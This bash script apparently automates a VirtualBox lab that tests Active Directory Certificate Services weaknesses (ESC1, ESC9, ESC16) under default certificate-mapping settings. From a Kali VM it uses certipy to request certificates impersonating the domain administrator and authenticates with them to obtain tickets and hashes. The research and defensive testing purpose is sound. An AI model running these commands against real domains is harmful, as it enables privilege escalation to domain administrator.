#!/usr/bin/env bash
# 2C-default-auths.sh <branch> - one verified true-default row: clear SCBE and
# CMM, verify from the export file, auth esc1 / esc1sid / esc9, power off.
set -uo pipefail
cd "$(dirname "$0")"
source ./00-lab-vars.sh
BR="${1:?branch}"
EVID="/opt/adcs-lab/evidence/02-config/2C/${BR}"
KALI='kali@10.0.1.154'; ASKPASS=/tmp/adcs-lab/askpass.sh
printf '#!/bin/sh\necho kali\n' > "$ASKPASS"; chmod +x "$ASKPASS"
log() { printf '[%s] %s\n' "$(date '+%H:%M:%S')" "$*"; }
vm_state() { "$VBM" showvminfo "$1" --machinereadable 2>/dev/null | tr -d '\r' | sed -n 's/^VMState="\(.*\)"/\1/p'; }
wait_guest() { local vm="$1"; local d=$(( $(date +%s) + 900 )); while [ "$(date +%s)" -lt "$d" ]; do "$VBM" guestcontrol "$vm" run --exe 'C:\Windows\System32\cmd.exe' --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --timeout 20000 -- /c echo GUEST_READY 2>/dev/null | tr -d '\r' | grep -q GUEST_READY && return 0; sleep 10; done; return 1; }
kali() { SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=20 "$KALI" "export PATH=\$HOME/.local/bin:\$PATH; unset KRB5CCNAME; cd /tmp/2C/$BR; $1" 2>/dev/null; }
gcf() { local vm="$1" t="$2" out; shift 2
    for i in 1 2 3 4 5; do
        out=$("$VBM" guestcontrol "$vm" run --exe 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --wait-stderr --timeout "$t" -- -NoProfile -NonInteractive -ExecutionPolicy Bypass "$@" 2>&1 | tr -d '\r')
        if ! printf '%s' "$out" | grep -q 'Error starting guest session'; then printf '%s\n' "$out"; return 0; fi
        sleep 45
    done
    printf '%s\n' "$out"; return 1
}

for vm in "$DC01_NAME" "$CA01_NAME"; do
    log "$vm: restore $BR"
    "$VBM" snapshot "$vm" restore "$BR" 2>&1 | tr -d '\r' | tail -1
    "$VBM" discardstate "$vm" >/dev/null 2>&1 || true
    "$VBM" modifyvm "$vm" --cpus 1 --paravirtprovider hyperv --large-pages off >/dev/null 2>&1 || true
done
"$VBM" startvm "$DC01_NAME" --type headless >/dev/null 2>&1
wait_guest "$DC01_NAME" || { log "DC01 timeout"; exit 1; }
log "DC01 ready"; sleep 60
"$VBM" startvm "$CA01_NAME" --type headless >/dev/null 2>&1
wait_guest "$CA01_NAME" || { log "CA01 timeout"; exit 1; }
log "CA01 ready"; sleep 30
"$VBM" startvm kali-linux-2025.2 --type headless >/dev/null 2>&1 || true
for i in $(seq 1 40); do kali 'echo KALI_READY' | grep -q KALI_READY && break; sleep 5; done
kali "mkdir -p /tmp/2C/$BR"

for f in 2C-20b-kdc-events-full.ps1 2C-21-clear-mapping.ps1 2C-22-set-scbe.ps1; do
    cp "ps/$f" "${LAB_BASE}/staging/$f"
    "$VBM" guestcontrol "$DC01_NAME" copyto --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        "${LAB_BASE_WIN}\\staging\\$f" "C:\\lab\\$f" >/dev/null 2>&1
done

# the certs: re-issue if the Kali workdir lost them (tmpfs)
ADMIN_SID="${ADMIN_SID:-S-1-5-21-1111111111-2222222222-3333333333-500}"
if ! kali "[ -s esc1.pfx ]"; then
    log "re-issue esc1/esc1sid/esc9"
    kali "timeout 150 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -target 10.0.0.11 -ns 10.0.0.10 -ldap-scheme ldap -template ESC1-SAN -upn administrator@lab.local -out esc1 > esc1-req.txt 2>&1"
    kali "timeout 150 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -target 10.0.0.11 -ns 10.0.0.10 -ldap-scheme ldap -template ESC1-SAN -upn administrator@lab.local -sid $ADMIN_SID -out esc1sid > esc1sid-req.txt 2>&1"
    kali "timeout 150 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -target 10.0.0.11 -ns 10.0.0.10 -ldap-scheme ldap -template ESC9-NoSecExt -out esc9 > esc9-req.txt 2>&1"
fi

# optional ESC16 on/off control pair, both issued well past the restart window
log "ESC16 on/off pair, issued well past the restart window"
cp ps/2C-50-ca-esc16-list.ps1 "${LAB_BASE}/staging/2C-50-ca-esc16-list.ps1"
"$VBM" guestcontrol "$CA01_NAME" copyto --username "$ADMIN_USER" --password "$ADMIN_PASS" \
    "${LAB_BASE_WIN}\\staging\\2C-50-ca-esc16-list.ps1" "C:\\lab\\2C-50-ca-esc16-list.ps1" >/dev/null 2>&1
sidcheck() { kali "test -s $1.pfx && certipy cert -pfx $1.pfx -nokey -out $1.pem >/dev/null 2>&1; openssl x509 -in $1.pem -outform DER 2>/dev/null | xxd -p | tr -d '\n' | grep -q 06092b0601040182371902"; }
issue_user() { kali "timeout 150 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -target 10.0.0.11 -ns 10.0.0.10 -ldap-scheme ldap -template User -out $1 > $1-req.txt 2>&1; echo RC=\$? >> $1-req.txt"; }

gcf "$CA01_NAME" 240000 -Command "certutil -setreg CA\EditFlags +0x4 | Out-Null; & 'C:\lab\2C-50-ca-esc16-list.ps1' -Action on -Tag '$BR-da-on'" | tail -2
log "list ON, restart settle 240s"
sleep 240
issue_user esc16on4
sleep 60
issue_user esc16on4b
gcf "$CA01_NAME" 240000 -Command "& 'C:\lab\2C-50-ca-esc16-list.ps1' -Action off -Tag '$BR-da-off'" | tail -2
log "list OFF, restart settle 240s"
sleep 240
issue_user esc16off4
sleep 60
issue_user esc16off4b
{
  for n in esc16on4 esc16on4b esc16off4 esc16off4b; do
    printf '%s sid_ext: ' "$n"; sidcheck "$n" && echo PRESENT || echo ABSENT
  done
} | tee "$EVID/item32-esc16-on-off-warm.txt"

log "clear and verify the default state"
okc=0
for t in 1 2 3 4 5; do
    out=$(gcf "$DC01_NAME" 120000 -Command "& 'C:\lab\2C-21-clear-mapping.ps1' -Tag '$BR-da'")
    printf '%s\n' "$out" | tail -3
    "$VBM" guestcontrol "$DC01_NAME" copyfrom --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        "C:\\lab\\export\\2C-clear-mapping-$BR-da.txt" "${LAB_BASE_WIN}\\staging\\da-$BR.txt" >/dev/null 2>&1
    if grep -aq "after_scbe=ABSENT" "${LAB_BASE}/staging/da-$BR.txt" 2>/dev/null; then okc=1; break; fi
    log "clear attempt $t unconfirmed"; sleep 45
done
[ "$okc" -eq 1 ] && log "default verified" || { log "never verified, aborting"; exit 1; }
sleep 15
for n in esc1 esc1sid esc9; do
    kali "timeout 120 certipy auth -pfx $n.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 > $n-auth-da.txt 2>&1; echo RC=\$? >> $n-auth-da.txt"
    printf '%s: ' "$n"; kali "grep -aE 'Got TGT|Got hash|mismatch|KDC_ERR|denied' $n-auth-da.txt 2>/dev/null | head -2" | tr '\n' ' '; echo
done | tee "$EVID/default-auths-da.txt"
gcf "$DC01_NAME" 120000 -Command "& 'C:\lab\2C-22-set-scbe.ps1' -Value 'absent' -Tag '$BR-da-done'" | tail -1
SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$KALI" "cd /tmp/2C/$BR && tar czf - *-auth-da.txt *.pfx esc16on3* dawarm*" 2>/dev/null | tar xzf - -C "$EVID" 2>/dev/null
for vm in "$DC01_NAME" "$CA01_NAME"; do "$VBM" guestcontrol "$vm" run --exe 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --timeout 60000 -- -NoProfile -Command "Stop-Computer -Force" >/dev/null 2>&1 || true; done
for vm in "$DC01_NAME" "$CA01_NAME"; do d=$(( $(date +%s) + 240 )); while [ "$(date +%s)" -lt "$d" ] && [ "$(vm_state "$vm")" != "poweroff" ]; do sleep 5; done; [ "$(vm_state "$vm")" = "poweroff" ] || "$VBM" controlvm "$vm" poweroff >/dev/null 2>&1; done
"$VBM" controlvm kali-linux-2025.2 acpipowerbutton >/dev/null 2>&1 || true
log "done: $(vm_state "$DC01_NAME")/$(vm_state "$CA01_NAME")"
